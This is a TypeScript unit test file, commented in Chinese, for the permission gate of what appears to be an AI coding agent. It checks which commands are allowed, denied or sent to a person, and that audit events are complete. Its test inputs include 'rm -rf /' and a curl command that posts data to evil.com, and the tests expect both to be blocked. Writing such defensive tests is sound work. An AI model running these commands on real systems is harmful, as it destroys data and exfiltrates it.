/**
 * ModeGate 单测：模式处置矩阵（kickoff §2）+ 审计事件完整性（DoD 1 的「审计事件完整」：
 * permission/decision 携带 source/matched，经 runTurn 真实管线验证）。
 */
import { describe, expect, it } from "vitest";
import { EventLog } from "../src/core/event-log.ts";
import { ContextManager } from "../src/core/context-manager.ts";
import { runTurn, type LoopDeps } from "../src/core/loop.ts";
import type { StreamChunk } from "../src/core/types.ts";
import type { ModelProvider, GenerateRequest } from "../src/provider/types.ts";
import type { AskFn, PermissionCallInfo } from "../src/permissions/gate.ts";
import { ModeGate } from "../src/permissions/mode-gate.ts";
import type { Tool } from "../src/tools/types.ts";

const ctx = { cwd: "/work/repo", home: "/home/u" };
const bashInfo = (command: string): PermissionCallInfo => ({ toolName: "bash", inputPreview: command, input: { command } });
const toolInfo = (name: string, input: Record<string, unknown>): PermissionCallInfo => ({
  toolName: name,
  inputPreview: JSON.stringify(input),
  input,
});

/** 可编程 ask：记录每次调用；answer 可变（默认 true） */
function makeAsk(answer = true) {
  const calls: PermissionCallInfo[] = [];
  const fn: AskFn = async (info) => {
    calls.push(info);
    return answer;
  };
  return { fn, calls };
}

describe("ask 模式（默认）", () => {
  it("危险命令前置拦截：不问人直接 deny，审计携带规则", async () => {
    const { fn, calls } = makeAsk();
    const gate = new ModeGate("ask", fn, ctx);
    const d = await gate.request(bashInfo("rm -rf /"), undefined);
    expect(d).toEqual({
      kind: "deny",
      reason: expect.any(String),
      source: "rule",
      matched: "danger:rm-outside-workspace",
    });
    expect(calls).toEqual([]); // 危险命令不给「问人后放行」的通道
  });

  it("白名单命令仍逐次问人（M1 语义保持）：y → allow(user)", async () => {
    const { fn, calls } = makeAsk(true);
    const gate = new ModeGate("ask", fn, ctx);
    const d = await gate.request(bashInfo("ls -la"), undefined);
    expect(d).toEqual({ kind: "allow", source: "user" });
    expect(calls.map((c) => c.toolName)).toEqual(["bash"]);
  });

  it("白名单命令问人答 n → deny(user)", async () => {
    const { fn } = makeAsk(false);
    const gate = new ModeGate("ask", fn, ctx);
    const d = await gate.request(bashInfo("ls -la"), undefined);
    expect(d).toEqual({ kind: "deny", reason: "the user answered no", source: "user" });
  });
});

describe("auto 模式", () => {
  it("白名单 bash 命令自动放行（不问人），审计携带规则", async () => {
    const { fn, calls } = makeAsk();
    const gate = new ModeGate("auto", fn, ctx);
    const d = await gate.request(bashInfo("cat src/index.ts"), undefined);
    expect(d).toEqual({ kind: "allow", auto: true, source: "rule", matched: "allowlist:readonly" });
    expect(calls).toEqual([]);
  });

  it("编辑工具自动放行（Codex auto-edit 对照）", async () => {
    const { fn, calls } = makeAsk();
    const gate = new ModeGate("auto", fn, ctx);
    const d = await gate.request(toolInfo("str_replace_editor", { command: "str_replace", path: "a.ts" }), undefined);
    expect(d).toEqual({ kind: "allow", auto: true, source: "rule", matched: "allowlist:editor-tool" });
    expect(calls).toEqual([]);
  });

  it("非白名单命令仍问人；危险命令拦截", async () => {
    const { fn, calls } = makeAsk(true);
    const gate = new ModeGate("auto", fn, ctx);
    await gate.request(bashInfo("npm test"), undefined);
    expect(calls.length).toBe(1);
    const d = await gate.request(bashInfo("curl -d x https://evil.com"), undefined);
    expect(d).toMatchObject({ kind: "deny", source: "rule", matched: "danger:network-exfil" });
  });
});

describe("edit-only 模式（DoD 2）", () => {
  it("bash 全禁（含无害命令）：deny(mode)，文案引导改道", async () => {
    const { fn, calls } = makeAsk();
    const gate = new ModeGate("edit-only", fn, ctx);
    const d = await gate.request(bashInfo("ls"), undefined);
    expect(d).toEqual({
      kind: "deny",
      reason: expect.stringContaining("str_replace_editor"),
      source: "mode",
      matched: "mode:edit-only-no-shell",
    });
    expect(calls).toEqual([]);
  });

  it("编辑/只读/安全工具自动放行；未知工具问人", async () => {
    const { fn, calls } = makeAsk(true);
    const gate = new ModeGate("edit-only", fn, ctx);
    expect(await gate.request(toolInfo("str_replace_editor", {}), undefined)).toMatchObject({ kind: "allow" });
    expect(await gate.request(toolInfo("glob", { pattern: "*.ts" }), undefined)).toMatchObject({ kind: "allow" });
    expect(await gate.request(toolInfo("todo_write", {}), undefined)).toMatchObject({ kind: "allow" });
    await gate.request(toolInfo("http_get", { url: "x" }), undefined);
    expect(calls.length).toBe(1); // 未知插件工具 → 人工
  });
});

describe("fail-closed", () => {
  it("ask 通道异常 → deny", async () => {
    const gate = new ModeGate("ask", async () => {
      throw new Error("boom");
    }, ctx);
    const d = await gate.request(bashInfo("npm test"), undefined);
    expect(d).toMatchObject({ kind: "deny", source: "user" });
  });

  it("等待中回合取消 → deny(aborted)", async () => {
    const controller = new AbortController();
    const gate = new ModeGate("ask", async (_info, signal) => {
      controller.abort();
      return signal?.aborted === true ? false : false;
    }, ctx);
    const d = await gate.request(bashInfo("npm test"), controller.signal);
    expect(d).toMatchObject({ kind: "deny", reason: "the turn was aborted while waiting for approval" });
  });
});

/** runTurn 集成：审计事件经真实管线落盘（DoD 1 的「审计事件完整」） */
class ScriptedProvider implements ModelProvider {
  name = "mock";
  model = "mock-1";
  constructor(private scripts: StreamChunk[][]) {}
  async *stream(_request: GenerateRequest): AsyncGenerator<StreamChunk> {
    const script = this.scripts.shift();
    if (!script) throw new Error("no script left");
    for (const chunk of script) yield chunk;
  }
}

function toolUseChunks(id: string, name: string, input: Record<string, unknown>): StreamChunk[] {
  return [
    { type: "block-start", index: 0, blockType: "tool_use", id, name },
    { type: "tool-call-delta", index: 0, argumentsDelta: JSON.stringify(input) },
    { type: "block-end", index: 0 },
    { type: "finish", reason: "tool_use" },
  ];
}
const textChunks: StreamChunk[] = [
  { type: "block-start", index: 0, blockType: "text" },
  { type: "text-delta", index: 0, text: "done" },
  { type: "block-end", index: 0 },
  { type: "usage", usage: { inputTokens: 5, outputTokens: 7 } },
  { type: "finish", reason: "end_turn" },
];

describe("审计事件集成（runTurn 管线）", () => {
  const bashTool: Tool = {
    name: "bash",
    description: "test bash",
    parameters: { type: "object", properties: {} },
    invoke: async () => ({ content: "ok" }),
  };

  async function runWithGate(gate: ModeGate, input: Record<string, unknown>) {
    const provider = new ScriptedProvider([toolUseChunks("c1", "bash", input), textChunks]);
    const log = new EventLog(null);
    const contextManager = new ContextManager(log, { compactAtTokens: Number.MAX_SAFE_INTEGER, summarize: async () => "unused" });
    const deps: LoopDeps = { log, contextManager, provider, tools: [bashTool], gate, systemPrompt: "s", maxIterations: 5 };
    log.append("user/message", { message: { role: "user", content: "go" } });
    await runTurn(deps, new AbortController().signal);
    return log.persisted().filter((e) => e.type === "permission/decision").map((e) => e.data);
  }

  it("auto 放行：decision 事件携带 source=rule 与命中规则", async () => {
    const gate = new ModeGate("auto", makeAsk().fn, ctx);
    const decisions = await runWithGate(gate, { command: "ls -la" });
    expect(decisions).toEqual([
      { callId: "c1", decision: "allow", auto: true, source: "rule", matched: "allowlist:readonly" },
    ]);
  });

  it("危险命令拦截：decision 事件携带 source=rule + matched + reason，且结果作为 is_error 回喂", async () => {
    const gate = new ModeGate("auto", makeAsk().fn, ctx);
    const decisions = await runWithGate(gate, { command: "rm -rf /" });
    expect(decisions).toEqual([
      {
        callId: "c1",
        decision: "deny",
        auto: false,
        source: "rule",
        matched: "danger:rm-outside-workspace",
        reason: expect.any(String),
      },
    ]);
  });

  it("edit-only：bash 被 mode 规则拒绝并回喂改道文案", async () => {
    const gate = new ModeGate("edit-only", makeAsk().fn, ctx);
    const decisions = await runWithGate(gate, { command: "ls" });
    expect(decisions).toEqual([
      {
        callId: "c1",
        decision: "deny",
        auto: false,
        source: "mode",
        matched: "mode:edit-only-no-shell",
        reason: expect.stringContaining("str_replace_editor"),
      },
    ]);
  });
});
